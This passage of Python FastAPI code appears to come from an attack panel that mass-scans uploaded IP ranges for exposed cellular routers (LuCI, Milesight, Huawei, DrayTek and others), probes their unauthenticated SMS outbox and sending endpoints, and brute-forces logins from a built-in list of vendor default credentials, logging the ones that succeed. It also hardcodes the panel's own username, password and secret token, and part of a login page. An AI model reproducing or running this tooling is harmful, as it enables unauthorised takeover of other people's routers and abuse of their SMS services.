        while idx < total:
            if job.get("status") == "stopped":
                return
            end_idx = min(idx + CHUNK_SIZE, total)
            chunk_futs = {}
            for i2 in range(idx, end_idx):
                fut = ex.submit(_luci_check_router, targets[i2], timeout)
                chunk_futs[fut] = targets[i2]
            for fut in as_completed(chunk_futs):
                if job.get("status") == "stopped":
                    for f in chunk_futs: f.cancel()
                    return
                try:
                    res = fut.result()
                    if res:
                        job["results"].append(res)
                        if res.get("has_sms"):
                            job["sms_count"] = job.get("sms_count", 0) + 1
                except Exception:
                    pass
                job["done"] += 1
            idx = end_idx
            _save_luci_scan()


async def _run_luci_scan(jid, targets, timeout, threads):
    try:
        await asyncio.to_thread(_luci_scan_sync, jid, targets, timeout, threads)
    except Exception as e:
        LUCI_SCAN_JOBS[jid]["error"] = str(e)[:200]
        LUCI_SCAN_JOBS[jid]["status"] = "error"
        _save_luci_scan(); return
    if LUCI_SCAN_JOBS[jid].get("status") != "stopped":
        LUCI_SCAN_JOBS[jid]["status"] = "completed"
    _save_luci_scan()

@app.post("/start-luci-scan")
async def start_luci_scan(
    file: UploadFile = File(...),
    ports_file: UploadFile = File(None),
    timeout: float = Form(4.5),
    threads: int = Form(30),
):
    raw = await file.read()
    lines = [ln.strip() for ln in raw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not lines: raise HTTPException(400, "Empty IPs file")
    ip_only = []
    ip_with_port = []
    for line in lines:
        if "/" in line:
            try:
                net = ipaddress.ip_network(line, strict=False)
                ip_only.extend(str(ip) for ip in net.hosts())
            except Exception: pass
        elif "-" in line and "." in line and ":" not in line:
            try:
                parts = line.split("-")
                if len(parts) == 2:
                    start_ip = ipaddress.ip_address(parts[0].strip())
                    end_str = parts[1].strip()
                    if "." in end_str:
                        end_ip = ipaddress.ip_address(end_str)
                    else:
                        last_oct = str(start_ip).rsplit(".", 1)[0]
                        end_ip = ipaddress.ip_address(f"{last_oct}.{end_str}")
                    for ip_int in range(int(start_ip), int(end_ip)+1):
                        ip_only.append(str(ipaddress.ip_address(ip_int)))
            except Exception: pass
        elif ":" in line:
            ip_with_port.append(line)
        else:
            ip_only.append(line)
    ports = []
    if ports_file and ports_file.filename:
        praw = await ports_file.read()
        plines = [ln.strip() for ln in praw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
        for p in plines:
            for pp in p.replace(",", " ").split():
                try:
                    pn = int(pp)
                    if 1 <= pn <= 65535: ports.append(pn)
                except Exception: pass
        if not ports:
            raise HTTPException(400, "No valid ports in ports file")
    targets = list(ip_with_port)
    if ports:
        for ip in ip_only:
            for port in ports:
                targets.append(f"{ip}:{port}")
    else:
        for ip in ip_only:
            targets.append(f"{ip}:80")
    if not targets:
        raise HTTPException(400, "No valid targets")
    timeout = max(1.0, min(timeout, 30.0))
    threads = max(1, min(threads, 100))
    jid = str(uuid.uuid4())[:8]
    LUCI_SCAN_JOBS[jid] = {"status":"running","total":len(targets),"done":0,"results":[],"sms_count":0,
                           "timeout":timeout,"threads":threads,"created_at":datetime.utcnow().isoformat(),
                           "started_at":datetime.utcnow().isoformat()}
    _save_luci_scan()
    asyncio.create_task(_run_luci_scan(jid, targets, timeout, threads))
    return {"job_id": jid, "total": len(targets)}

@app.get("/status-luci-scan/{jid}")
async def status_luci_scan(jid: str):
    if jid not in LUCI_SCAN_JOBS: raise HTTPException(404)
    j = LUCI_SCAN_JOBS[jid]
    eta = None
    rate = None
    if j.get("started_at") and j.get("done", 0) > 0 and j.get("status") == "running":
        try:
            start_dt = datetime.fromisoformat(j["started_at"])
            elapsed = (datetime.utcnow() - start_dt).total_seconds()
            if elapsed > 0:
                rate = j["done"] / elapsed
                remaining = j["total"] - j["done"]
                if rate > 0:
                    eta = int(remaining / rate)
        except Exception:
            pass
    return {"status":j.get("status",""),"total":j.get("total",0),"done":j.get("done",0),
            "found_count":len(j.get("results",[])),"sms_count":j.get("sms_count",0),
            "eta_seconds":eta,"rate_per_sec":round(rate,2) if rate else None,
            "results":j.get("results",[])[-50:]}

@app.post("/stop-luci-scan/{jid}")
async def stop_luci_scan(jid: str):
    if jid not in LUCI_SCAN_JOBS: raise HTTPException(404)
    j = LUCI_SCAN_JOBS[jid]
    if j.get("status") in ("completed","error"): return {"ok": False}
    j["status"] = "stopped"; _save_luci_scan()
    return {"ok": True, "done": j.get("done",0)}

@app.get("/download-luci-scan/{jid}")
async def download_luci_scan(jid: str):
    if jid not in LUCI_SCAN_JOBS: raise HTTPException(404)
    lines = [r.get("line","") for r in LUCI_SCAN_JOBS[jid].get("results",[]) if r.get("line")]
    if not lines: raise HTTPException(400, "No results")
    content = "\n".join(lines) + "\n"
    return StreamingResponse(iter([content]), media_type="text/plain; charset=utf-8",
        headers={"Content-Disposition": f'attachment; filename="luci_scan_{jid}.txt"'})

@app.get("/luci-scan-jobs")
async def luci_scan_jobs():
    items = [{"job_id":k,"status":v.get("status",""),"total":v.get("total",0),"done":v.get("done",0),
              "found_count":len(v.get("results",[])),"sms_count":v.get("sms_count",0),
              "created_at":v.get("created_at","")} for k,v in LUCI_SCAN_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}


# ===== BCS / Milesight Scanner =====
BCS_KNOWN_MODELS = {"UR32","UR32L","UR35","UR41","UR75","UR75S","UF51","UR32X","BCS","BCS-R4GDS"}
BCS_KNOWN_OEM = {"4801","0000","0001","4800","4802"}
BCS_KNOWN_PN = ("L04","L05","L07","L08","MS","UR")
BCS_KNOWN_STRINGS = ["yruo","yruo_sms","yruo_status","yruo_port","BCS Router","Milesight","nowSupportModel","router_login_logo","oem4801","oem0000","32.3.4801","modem_status","SMS Send"]

def _bcs_make_session():
    import requests as _r
    sess = _r.Session()
    adapter = HTTPAdapter(max_retries=Retry(total=1, backoff_factor=0.15))
    sess.mount("http://", adapter)
    sess.mount("https://", adapter)
    sess.headers.update({
        "User-Agent": "Mozilla/5.0 (compatible; MilesightScanner/2.0)",
        "X-Requested-With": "XMLHttpRequest",
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
    })
    return sess

def _bcs_is_milesight(data, text):
    model = str(data.get("model","")).upper()
    oem = str(data.get("oem",""))
    rtver = str(data.get("rtver",""))
    pn = str(data.get("pn","")).upper()
    if any(m in model for m in BCS_KNOWN_MODELS): return True
    if oem in BCS_KNOWN_OEM: return True
    if any(pn.startswith(pr) for pr in BCS_KNOWN_PN): return True
    if "4801" in rtver or "32.3." in rtver or "35." in rtver: return True
    tl = text.lower()
    if any(ss.lower() in tl for ss in BCS_KNOWN_STRINGS): return True
    return False

def _bcs_check_sms(sess, base, timeout):
    try:
        payload = {"id":99,"execute":1,"core":"yruo_sms","function":"query_outbox",
                   "values":[{"base":"query_outbox","limit":1,"start":0}]}
        r = sess.post(f"{base}/cgi", data=json.dumps(payload), timeout=timeout, verify=False)
        body = r.text.lower()
        if "yruo_sms" in body or "sms_" in body or "outbox" in body or "inbox" in body:
            return True
    except Exception: pass
    try:
        payload = {"id":4,"execute":1,"core":"yruo_status","function":"get","values":[{"base":"summary"}]}
        r = sess.post(f"{base}/cgi", data=json.dumps(payload), timeout=timeout, verify=False)
        body = r.text.lower()
        if any(x in body for x in ["sms","modem_status",'"cell"',"cur_sim"]):
            return True
    except Exception: pass
    try:
        r = sess.get(f"{base}/login.html", timeout=timeout, verify=False)
        if "yruo_sms" in r.text.lower() or "sms" in r.text.lower():
            return True
    except Exception: pass
    return False

def _bcs_probe(ip, port, timeout=4):
    for scheme in ("http","https"):
        base = f"{scheme}://{ip}:{port}"
        try:
            sess = _bcs_make_session()
            sess.headers["Origin"] = base
            sess.headers["Referer"] = f"{base}/login.html"
            r = sess.post(f"{base}/islogin", timeout=timeout, verify=False)
            if r.status_code != 200: continue
            text = r.text
            try: data = r.json()
            except Exception: data = {}
            if not _bcs_is_milesight(data, text): continue
            has_sms = _bcs_check_sms(sess, base, timeout)
            return {"ip": ip, "port": port, "scheme": scheme, "url": base,
                    "model": data.get("model",""), "oem": data.get("oem",""),
                    "rtver": data.get("rtver",""), "pn": data.get("pn",""),
                    "has_sms": has_sms}
        except Exception: continue
    return None

def _bcs_scan_sync(jid, targets, timeout, threads):
    job = BCS_SCAN_JOBS[jid]
    CHUNK_SIZE = 200
    from concurrent.futures import ThreadPoolExecutor, as_completed
    with ThreadPoolExecutor(max_workers=threads) as ex:
        idx = 0; total = len(targets)
        while idx < total:
            if job.get("status") == "stopped": return
            end_idx = min(idx + CHUNK_SIZE, total)
            chunk_futs = {}
            for i2 in range(idx, end_idx):
                ip, port = targets[i2]
                fut = ex.submit(_bcs_probe, ip, port, timeout)
                chunk_futs[fut] = targets[i2]
            for fut in as_completed(chunk_futs):
                if job.get("status") == "stopped":
                    for f in chunk_futs: f.cancel()
                    return
                try:
                    res = fut.result()
                    if res:
                        job["results"].append(res)
                        if res.get("has_sms"):
                            job["sms_count"] = job.get("sms_count",0) + 1
                except Exception: pass
                job["done"] += 1
            idx = end_idx
            _save_bcs_scan()

async def _run_bcs_scan(jid, targets, timeout, threads):
    try:
        await asyncio.to_thread(_bcs_scan_sync, jid, targets, timeout, threads)
    except Exception as e:
        BCS_SCAN_JOBS[jid]["error"] = str(e)[:200]
        BCS_SCAN_JOBS[jid]["status"] = "error"
        _save_bcs_scan(); return
    if BCS_SCAN_JOBS[jid].get("status") != "stopped":
        BCS_SCAN_JOBS[jid]["status"] = "completed"
    _save_bcs_scan()

@app.post("/start-bcs-scan")
async def start_bcs_scan(file: UploadFile = File(...), ports_file: UploadFile = File(None), timeout: int = Form(4), threads: int = Form(50)):
    raw = await file.read()
    lines = [ln.strip() for ln in raw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not lines: raise HTTPException(400, "Empty IPs file")
    ips = []
    for line in lines:
        if "/" in line:
            try:
                net = ipaddress.ip_network(line, strict=False)
                ips.extend(str(ip) for ip in net.hosts())
            except Exception: pass
        elif "-" in line and "." in line and ":" not in line:
            try:
                parts = line.split("-")
                if len(parts) == 2:
                    s_ip = ipaddress.ip_address(parts[0].strip())
                    e_str = parts[1].strip()
                    if "." in e_str: e_ip = ipaddress.ip_address(e_str)
                    else:
                        last_oct = str(s_ip).rsplit(".",1)[0]
                        e_ip = ipaddress.ip_address(f"{last_oct}.{e_str}")
                    for ipi in range(int(s_ip), int(e_ip)+1):
                        ips.append(str(ipaddress.ip_address(ipi)))
            except Exception: pass
        elif ":" in line:
            ips.append(line.split(":")[0])
        else:
            ips.append(line)
    ports = []
    if ports_file and ports_file.filename:
        praw = await ports_file.read()
        plines = [ln.strip() for ln in praw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
        for pp_line in plines:
            for pp in pp_line.replace(","," ").split():
                try:
                    pn = int(pp)
                    if 1 <= pn <= 65535: ports.append(pn)
                except Exception: pass
    if not ports: ports = [80, 443]
    targets = [(ip, port) for ip in ips for port in ports]
    if not targets: raise HTTPException(400, "No valid targets")
    timeout = max(1, min(timeout, 30)); threads = max(1, min(threads, 100))
    jid = str(uuid.uuid4())[:8]
    BCS_SCAN_JOBS[jid] = {"status":"running","total":len(targets),"done":0,"results":[],
        "sms_count":0,"timeout":timeout,"threads":threads,
        "created_at":datetime.utcnow().isoformat(),
        "started_at":datetime.utcnow().isoformat()}
    _save_bcs_scan()
    asyncio.create_task(_run_bcs_scan(jid, targets, timeout, threads))
    return {"job_id": jid, "total": len(targets)}

@app.get("/status-bcs-scan/{jid}")
async def status_bcs_scan(jid: str):
    if jid not in BCS_SCAN_JOBS: raise HTTPException(404)
    j = BCS_SCAN_JOBS[jid]
    eta = None; rate = None
    if j.get("started_at") and j.get("done",0) > 0 and j.get("status") == "running":
        try:
            sd = datetime.fromisoformat(j["started_at"])
            el = (datetime.utcnow() - sd).total_seconds()
            if el > 0:
                rate = j["done"] / el
                if rate > 0: eta = int((j["total"] - j["done"]) / rate)
        except Exception: pass
    return {"status":j.get("status",""),"total":j.get("total",0),"done":j.get("done",0),
            "found_count":len(j.get("results",[])),"sms_count":j.get("sms_count",0),
            "eta_seconds":eta,"rate_per_sec":round(rate,2) if rate else None,
            "results":j.get("results",[])[-50:]}

@app.post("/stop-bcs-scan/{jid}")
async def stop_bcs_scan(jid: str):
    if jid not in BCS_SCAN_JOBS: raise HTTPException(404)
    j = BCS_SCAN_JOBS[jid]
    if j.get("status") in ("completed","error"): return {"ok": False}
    j["status"] = "stopped"; _save_bcs_scan()
    return {"ok": True, "done": j.get("done",0)}

@app.get("/download-bcs-scan/{jid}")
async def download_bcs_scan(jid: str, sms_only: int = 0):
    if jid not in BCS_SCAN_JOBS: raise HTTPException(404)
    results = BCS_SCAN_JOBS[jid].get("results",[])
    lines = []
    for r in results:
        if sms_only and not r.get("has_sms"): continue
        lines.append("%s:%s | %s | model=%s | oem=%s | ver=%s | SMS=%s" % (
            r.get("ip",""), r.get("port",""), r.get("scheme",""),
            r.get("model",""), r.get("oem",""), r.get("rtver",""),
            r.get("has_sms", False)))
    if not lines: raise HTTPException(400, "No results")
    content = "\n".join(lines) + "\n"
    fname = ("bcs_sms_%s.txt" % jid) if sms_only else ("bcs_all_%s.txt" % jid)
    return StreamingResponse(iter([content]), media_type="text/plain; charset=utf-8",
        headers={"Content-Disposition": 'attachment; filename="%s"' % fname})

@app.get("/bcs-scan-jobs")
async def bcs_scan_jobs():
    items = [{"job_id":k,"status":v.get("status",""),"total":v.get("total",0),"done":v.get("done",0),
              "found_count":len(v.get("results",[])),"sms_count":v.get("sms_count",0),
              "created_at":v.get("created_at","")} for k,v in BCS_SCAN_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}


def _wolf_make_session():
    sess = requests.Session()
    adapter = HTTPAdapter(max_retries=Retry(total=0), pool_connections=50, pool_maxsize=50)
    sess.mount("http://", adapter)
    sess.mount("https://", adapter)
    sess.headers.update({"User-Agent": WOLF_UA, "Accept": "*/*", "Connection": "close"})
    sess.verify = False
    return sess

def _wolf_check_target(ip, port, timeout=4):
    if not _WOLF_FP_AVAILABLE: return []
    results = []
    session = _wolf_make_session()
    protocols = ["https", "http"] if port in (443, 8443) else ["http", "https"]
    for proto in protocols:
        base = f"{proto}://{ip}:{port}"
        for path in WOLF_PATHS:
            url = base + path
            try:
                r = session.get(url, timeout=(2, timeout), allow_redirects=True)
                text = r.text or ""
                title = ""
                low = text.lower()
                if "<title>" in low:
                    try:
                        title = low.split("<title>")[1].split("</title>")[0][:100].strip()
                    except Exception: pass
                matches = _wolf_match_fp(text, dict(r.headers), title)
                if matches and matches[0]["score"] >= 70:
                    top = matches[0]
                    results.append({"ip":ip,"port":port,"url":url,"status":r.status_code,
                        "title":title[:80],"vendor":top["name"],"vendor_id":top["id"],
                        "score":top["score"],"keywords":top["matched_keywords"],
                        "server":r.headers.get("Server","N/A"),
                        "notes":top.get("notes",""),"probe":None,
                        "timestamp":datetime.utcnow().isoformat()})
                    return results
            except Exception: continue
        if results: break
    return results

def _wolf_probe_sms(item, timeout=4):
    session = _wolf_make_session()
    ip, port = item["ip"], item["port"]
    vid = item.get("vendor_id", "")
    probes = []
    if vid == "milesight":
        for proto in ("http","https"):
            try:
                r = session.post(f"{proto}://{ip}:{port}/cgi",
                    data='{"id":1,"execute":1,"core":"yruo_sms","function":"query_outbox"}',
                    timeout=timeout, headers={"Content-Type":"application/x-www-form-urlencoded"})
                if r.status_code == 200 and any(x in r.text.lower() for x in ("outbox","yruo","sms")):
                    probes.append("milesight_cgi_open"); break
            except Exception: pass
    if vid == "huawei_cpe":
        for proto in ("http","https"):
            try:
                r = session.get(f"{proto}://{ip}:{port}/api/webserver/SesTokInfo", timeout=timeout)
                if r.status_code == 200 and any(x in r.text.lower() for x in ("tokinfo","session","<?xml")):
                    probes.append("huawei_api_reachable"); break
            except Exception: pass
    if vid in ("draytek","tplink_lte"):
        for proto in ("http","https"):
            try:
                r = session.get(f"{proto}://{ip}:{port}/cgi-bin/sms_send", timeout=timeout)
                if r.status_code in (200,401,403):
                    probes.append("sms_send_endpoint"); break
            except Exception: pass
    if vid == "netgear_lte":
        for proto in ("http","https"):
            try:
                r = session.get(f"{proto}://{ip}:{port}/api/model.json", timeout=timeout)
                if r.status_code == 200 and "sms" in r.text.lower():
                    probes.append("netgear_sms_api"); break
            except Exception: pass
    return ",".join(probes) if probes else "none"

# ===== WOLF CREDENTIALS TESTER =====
WOLF_CRED_DB = {
    "milesight": {"method":"form","path":"/","uf":"username","pf":"password","creds":[("admin","password"),("admin","admin"),("admin","milesight")]},
    "draytek": {"method":"form","path":"/cgi-bin/login","uf":"username","pf":"password","creds":[("admin","admin"),("admin","")]},
    "tplink_lte": {"method":"form","path":"/","uf":"username","pf":"password","creds":[("admin","admin")]},
    "tenda_4g": {"method":"form","path":"/login/Auth","uf":"username","pf":"password","creds":[("admin","admin")]},
    "sierra": {"method":"form","path":"/login","uf":"username","pf":"password","creds":[("user","12345"),("admin","admin"),("sconsole","12345")]},
    "peplink": {"method":"form","path":"/cgi-bin/MANGA/login.cgi","uf":"username","pf":"password","creds":[("admin","admin")]},
    "robustel": {"method":"form","path":"/","uf":"username","pf":"password","creds":[("admin","admin"),("admin","robustel")]},
    "zte_cpe": {"method":"form","path":"/","uf":"username","pf":"password","creds":[("admin","admin"),("admin","")]},
    "glinet": {"method":"form","path":"/cgi-bin/luci","uf":"luci_username","pf":"luci_password","creds":[("root",""),("admin","goodlife")]},
    "inhand": {"method":"form","path":"/","uf":"username","pf":"password","creds":[("adm","123456"),("admin","admin")]},
    "fourfaith": {"method":"form","path":"/","uf":"username","pf":"password","creds":[("admin","admin"),("admin","")]},
    "pusr": {"method":"form","path":"/","uf":"username","pf":"password","creds":[("admin","admin"),("admin","")]},
    "multitech": {"method":"form","path":"/","uf":"username","pf":"password","creds":[("admin","admin"),("admin","")]},
    "zyxel_lte": {"method":"form","path":"/login","uf":"username","pf":"password","creds":[("admin","1234"),("admin","admin")]},
    "cudy": {"method":"form","path":"/cgi-bin/luci","uf":"luci_username","pf":"luci_password","creds":[("admin","admin")]},
    "old_gprs_oem": {"method":"form","path":"/","uf":"username","pf":"password","creds":[("admin","admin"),("admin","")]},
    "netgear_lte": {"method":"basic_auth","creds":[("admin","password"),("admin","admin")]},
    "advantech": {"method":"basic_auth","creds":[("root","root"),("admin","admin")]},
    "asus_4g": {"method":"basic_auth","creds":[("admin","admin")]},
    "moxa": {"method":"skip","creds":[("admin","moxa")],"note":"needs MD5 nonce"},
    "huawei_cpe": {"method":"skip","creds":[("admin","admin")],"note":"needs SHA256+token"},
    "qtech": {"method":"skip","creds":[("admin","admin")],"note":"needs CSRF"},
    "digi": {"method":"skip","creds":[("admin","admin")],"note":"needs special"},
}

def _wolf_detect_login_success(resp, session):
    low = (resp.text or "").lower()
    if 'type="password"' in low or "type='password'" in low: return False
    if 'name="password"' in low or "name='password'" in low: return False
    if 'name="passwd"' in low or 'name="pass"' in low: return False
    try:
        for c in session.cookies:
            cn = c.name.lower()
            if cn in ("session","sessionid","session_id","sid","auth","token","auth_token","login_token"):
                return True
    except Exception: pass
    for mk in ('href="logout"', "href='/logout'", 'href="/logout"', "sign out", "log out", ">logout<"):
        if mk in low: return True
    ct = (resp.headers.get("Content-Type","") or "").lower()
    if "json" in ct:
        try:
            j = resp.json()
            if isinstance(j, dict):
                if j.get("success") is True or j.get("status") == "ok" or j.get("result") == "success" or j.get("code") == 0:
                    return True
                if j.get("success") is False or j.get("status") == "fail":
                    return False
        except Exception: pass
    url = (resp.url or "").lower()
    if "/login" not in url and resp.status_code == 200 and len(resp.text or "") > 100:
        return True
    return False

def _wolf_try_creds(item, timeout=4):
    vid = item.get("vendor_id", "")
    cfg = WOLF_CRED_DB.get(vid)
    if not cfg: return {"tried": 0, "success": None, "note": "no creds in DB"}
    if cfg.get("method") == "skip":
        return {"tried": 0, "success": None, "note": cfg.get("note", "skipped")}
    creds = cfg.get("creds", [])
    if not creds: return {"tried": 0, "success": None, "note": "no creds"}
    ip, port = item["ip"], item["port"]
    proto = (item.get("url","http://") or "http://").split("://")[0] or "http"
    base = f"{proto}://{ip}:{port}"
    method = cfg.get("method", "form")
    tried = 0
    if method == "basic_auth":
        for user, pwd in creds:
            tried += 1
            try:
                sess = _wolf_make_session()
                r = sess.get(base + "/", auth=(user, pwd), timeout=timeout, allow_redirects=True)
                if r.status_code == 200 and 'type="password"' not in (r.text or "").lower():
                    return {"tried": tried, "success": f"{user}/{pwd}", "note": "basic_auth"}
            except Exception: continue
        return {"tried": tried, "success": None, "note": "basic_auth failed"}
    path = cfg.get("path", "/"); uf = cfg.get("uf","username"); pf = cfg.get("pf","password")
    for user, pwd in creds:
        tried += 1
        try:
            sess = _wolf_make_session()
            sess.get(base + path, timeout=timeout, allow_redirects=True)
            r = sess.post(base + path, data={uf: user, pf: pwd},
                         timeout=timeout, allow_redirects=True, verify=False)
            if _wolf_detect_login_success(r, sess):
                return {"tried": tried, "success": f"{user}/{pwd}", "note": "form"}
        except Exception: continue
    return {"tried": tried, "success": None, "note": "form failed"}


def _wolf_scan_sync(jid, targets, timeout, threads, do_probe, do_creds=False):
    job = WOLF_SCAN_JOBS[jid]
    CHUNK_SIZE = 200
    from concurrent.futures import ThreadPoolExecutor, as_completed
    with ThreadPoolExecutor(max_workers=threads) as ex:
        idx = 0; total = len(targets)
        while idx < total:
            if job.get("status") == "stopped": return
            end_idx = min(idx + CHUNK_SIZE, total)
            chunk_futs = {}
            for i2 in range(idx, end_idx):
                ip, port = targets[i2]
                chunk_futs[ex.submit(_wolf_check_target, ip, port, timeout)] = targets[i2]
            for fut in as_completed(chunk_futs):
                if job.get("status") == "stopped":
                    for f in chunk_futs: f.cancel()
                    return
                try:
                    results = fut.result()
                    if results:
                        for item in results:
                            if do_probe:
                                item["probe"] = _wolf_probe_sms(item, timeout)
                            if do_creds:
                                item["creds"] = _wolf_try_creds(item, timeout)
                                if item["creds"].get("success"):
                                    job["creds_count"] = job.get("creds_count", 0) + 1
                            job["results"].append(item)
                            if item.get("probe") and item["probe"] != "none":
                                job["probe_count"] = job.get("probe_count", 0) + 1
                except Exception: pass
                job["done"] += 1
            idx = end_idx
            _save_wolf_scan()

async def _run_wolf_scan(jid, targets, timeout, threads, do_probe, do_creds=False):
    try:
        await asyncio.to_thread(_wolf_scan_sync, jid, targets, timeout, threads, do_probe, do_creds)
    except Exception as e:
        WOLF_SCAN_JOBS[jid]["error"] = str(e)[:200]
        WOLF_SCAN_JOBS[jid]["status"] = "error"; _save_wolf_scan(); return
    if WOLF_SCAN_JOBS[jid].get("status") != "stopped":
        WOLF_SCAN_JOBS[jid]["status"] = "completed"
    _save_wolf_scan()

@app.post("/start-wolf-scan")
async def start_wolf_scan(file: UploadFile = File(...), ports_file: UploadFile = File(None), timeout: int = Form(4), threads: int = Form(40), probe: str = Form("false"), try_creds: str = Form("false")):
    if not _WOLF_FP_AVAILABLE:
        raise HTTPException(400, "fingerprints.py not found on server")
    raw = await file.read()
    lines = [ln.strip() for ln in raw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not lines: raise HTTPException(400, "Empty IPs file")
    ips = []
    for line in lines:
        if "/" in line:
            try:
                net = ipaddress.ip_network(line, strict=False)
                ips.extend(str(ip) for ip in net.hosts())
            except Exception: pass
        elif "-" in line and "." in line and ":" not in line:
            try:
                parts = line.split("-")
                if len(parts) == 2:
                    s_ip = ipaddress.ip_address(parts[0].strip())
                    e_str = parts[1].strip()
                    if "." in e_str: e_ip = ipaddress.ip_address(e_str)
                    else:
                        lo = str(s_ip).rsplit(".",1)[0]
                        e_ip = ipaddress.ip_address(f"{lo}.{e_str}")
                    for ipi in range(int(s_ip), int(e_ip)+1):
                        ips.append(str(ipaddress.ip_address(ipi)))
            except Exception: pass
        elif ":" in line: ips.append(line.split(":")[0])
        else: ips.append(line)
    ports = []
    if ports_file and ports_file.filename:
        praw = await ports_file.read()
        for pl in [ln.strip() for ln in praw.decode("utf-8","ignore").splitlines() if ln.strip() and not ln.startswith("#")]:
            for pp in pl.replace(","," ").split():
                try:
                    pn = int(pp)
                    if 1 <= pn <= 65535: ports.append(pn)
                except Exception: pass
    if not ports: ports = [80, 443]
    targets = [(ip, port) for ip in ips for port in ports]
    if not targets: raise HTTPException(400, "No valid targets")
    timeout = max(1, min(timeout, 30)); threads = max(1, min(threads, 100))
    do_probe = str(probe).lower() in ("true","1","yes","on")
    do_creds = str(try_creds).lower() in ("true","1","yes","on")
    jid = str(uuid.uuid4())[:8]
    WOLF_SCAN_JOBS[jid] = {"status":"running","total":len(targets),"done":0,
        "results":[],"probe_count":0,"creds_count":0,"timeout":timeout,"threads":threads,"probe":do_probe,"try_creds":do_creds,
        "created_at":datetime.utcnow().isoformat(),"started_at":datetime.utcnow().isoformat()}
    _save_wolf_scan()
    asyncio.create_task(_run_wolf_scan(jid, targets, timeout, threads, do_probe, do_creds))
    return {"job_id": jid, "total": len(targets)}

@app.get("/status-wolf-scan/{jid}")
async def status_wolf_scan(jid: str):
    if jid not in WOLF_SCAN_JOBS: raise HTTPException(404)
    j = WOLF_SCAN_JOBS[jid]
    eta = None; rate = None
    if j.get("started_at") and j.get("done",0) > 0 and j.get("status") == "running":
        try:
            sd = datetime.fromisoformat(j["started_at"])
            el = (datetime.utcnow() - sd).total_seconds()
            if el > 0:
                rate = j["done"] / el
                if rate > 0: eta = int((j["total"] - j["done"]) / rate)
        except Exception: pass
    return {"status":j.get("status",""),"total":j.get("total",0),"done":j.get("done",0),
            "found_count":len(j.get("results",[])),"probe_count":j.get("probe_count",0),
            "creds_count":j.get("creds_count",0),
            "eta_seconds":eta,"rate_per_sec":round(rate,2) if rate else None,
            "results":j.get("results",[])[-50:]}

@app.post("/stop-wolf-scan/{jid}")
async def stop_wolf_scan(jid: str):
    if jid not in WOLF_SCAN_JOBS: raise HTTPException(404)
    j = WOLF_SCAN_JOBS[jid]
    if j.get("status") in ("completed","error"): return {"ok": False}
    j["status"] = "stopped"; _save_wolf_scan()
    return {"ok": True, "done": j.get("done",0)}

@app.get("/wolf-vendors/{jid}")
async def wolf_vendors(jid: str):
    if jid not in WOLF_SCAN_JOBS: raise HTTPException(404)
    job = WOLF_SCAN_JOBS[jid]
    vendors = {}
    for r in job.get("results", []):
        vid = r.get("vendor_id", "unknown")
        vname = r.get("vendor", "Unknown")
        if vid not in vendors:
            vendors[vid] = {"id": vid, "name": vname, "count": 0}
        vendors[vid]["count"] += 1
    items = sorted(vendors.values(), key=lambda x: -x["count"])
    return {"vendors": items}

@app.get("/download-wolf/{jid}")
async def download_wolf(jid: str, vendor: str = ""):
    if jid not in WOLF_SCAN_JOBS: raise HTTPException(404)
    job = WOLF_SCAN_JOBS[jid]
    lines = []
    for r in job.get("results", []):
        if vendor and r.get("vendor_id") != vendor: continue
        lines.append("%s:%s" % (r["ip"], r["port"]))
    if not lines: raise HTTPException(400, "No results")
    content = "\n".join(lines) + "\n"
    fname = f"wolf_{vendor}_{jid}.txt" if vendor else f"wolf_all_{jid}.txt"
    return StreamingResponse(iter([content]), media_type="text/plain; charset=utf-8",
        headers={"Content-Disposition": f'attachment; filename="{fname}"'})

@app.get("/wolf-scan-jobs")
async def wolf_scan_jobs():
    items = [{"job_id":k,"status":v.get("status",""),"total":v.get("total",0),"done":v.get("done",0),
              "found_count":len(v.get("results",[])),"probe_count":v.get("probe_count",0),
              "created_at":v.get("created_at","")} for k,v in WOLF_SCAN_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}


# ===== AUTH (As3ad) =====
AUTH_USER = "As3ad"
AUTH_PASS = "As3ad"
AUTH_TOKEN = "as3ad_wolf_panel_2026_secret_v1"
AUTH_COOKIE = "as3ad_auth"
API_PATH_PREFIXES = (
    "start-", "status-", "next-", "stop-", "download-", "continue-",
    "scan-all", "wolf-", "luci-scan", "bcs-scan", "moxa-", "range-",
    "url-shot", "url-screenshot", "range-screenshot"
)

LOGIN_PAGE = """<!DOCTYPE html>
<html dir="rtl" lang="ar">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>As3ad · Login</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700;900&family=JetBrains+Mono:wght@400;700&display=swap" rel="stylesheet">
<style>
*{margin:0;padding:0;box-sizing:border-box}
html,body{height:100%;font-family:Cairo,sans-serif;background:#050508;color:#e8e8ee;overflow:hidden}
body::before{content:'';position:fixed;inset:0;background-image:linear-gradient(rgba(0,255,157,.03) 1px,transparent 1px),linear-gradient(90deg,rgba(0,255,157,.03) 1px,transparent 1px);background-size:40px 40px;pointer-events:none;z-index:0}
body::after{content:'';position:fixed;inset:0;background:radial-gradient(circle at 50% 50%,rgba(0,255,157,.08),transparent 60%);pointer-events:none;z-index:0}
.login-wrap{position:relative;z-index:1;height:100%;display:flex;align-items:center;justify-content:center;padding:20px}
.login-card{width:100%;max-width:420px;background:rgba(13,13,20,.85);backdrop-filter:blur(20px);border:1px solid rgba(0,255,157,.2);border-radius:20px;padding:40px 32px;box-shadow:0 0 60px rgba(0,255,157,.15),0 0 100px rgba(0,255,157,.05),inset 0 1px 0 rgba(255,255,255,.05);animation:slideIn .5s ease}
@keyframes slideIn{from{opacity:0;transform:translateY(20px)}to{opacity:1;transform:translateY(0)}}
.login-logo{text-align:center;margin-bottom:32px}
.login-logo-icon{font-size:48px;margin-bottom:8px;display:block;filter:drop-shadow(0 0 20px #00ff9d)}
